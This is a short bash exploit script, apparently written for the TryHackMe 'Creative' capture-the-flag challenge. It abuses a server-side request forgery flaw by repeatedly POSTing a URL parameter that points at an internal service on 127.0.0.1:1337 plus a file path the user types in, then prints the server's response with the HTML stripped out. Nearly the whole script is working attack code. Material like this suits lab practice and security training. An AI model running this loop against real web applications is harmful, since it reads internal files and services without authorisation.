#!/usr/bin/env bash

# This script was developed for "Creative" Challenge of THM Platform
# Vulnerability: SSRF (Server Side Request Forgery)
# The missuse of this script is not allowed

trap 'echo -e "\nBYE!\n"; exit 0' INT

url="$1"
[[ -z "$url" ]] && {
    echo -e "\n\tUsage: ./$0 <URL>\n"
    exit 1
}

# Globals
if (( $(tput colors 2>/dev/null || echo 0) >= 256 )); then
    redC=$'\e[38;5;124m'
    greenC=$'\e[38;5;28m'
    italic=$'\e[3m'
    resetC=$'\e[0m'
else
    redC=''
    greenC=''
    italic=''
    resetC=''
fi


# If not 'html2text' package
ursp=""

! command -v html2text &>/dev/null && {
    echo -e "\n${redC}[WARNING]${resetC} 'html2text' package is not installed!\n"
    while [[ ! "$ursp" =~ ^[yYnN]$ ]]; do
        read -r -s -n 1 -p"${italic} Do you want to install?${resetC} [y/n] >> " ursp; echo
    done
    ursp=${ursp,,}
    if [[ "$ursp" =~ ^[y]$ ]]; then
        sudo apt install html2text
    else
        echo -e "\n${redC}[x]${resetC} Sorry you can't use this script with 'html2text'\n"
        exit 1
    fi
}

partial_payload="http://127.0.0.1:1337"

while true; do
    read -r -p "${greenC}File >>${resetC}  " file
    req=$(curl -sL "$url" -X POST -d "url=${partial_payload}${file}" | grep -vE 'meta|head|h[1-9]|ul|DOCTYPE|title|html|body')
    echo -e "\n$req"
    
done


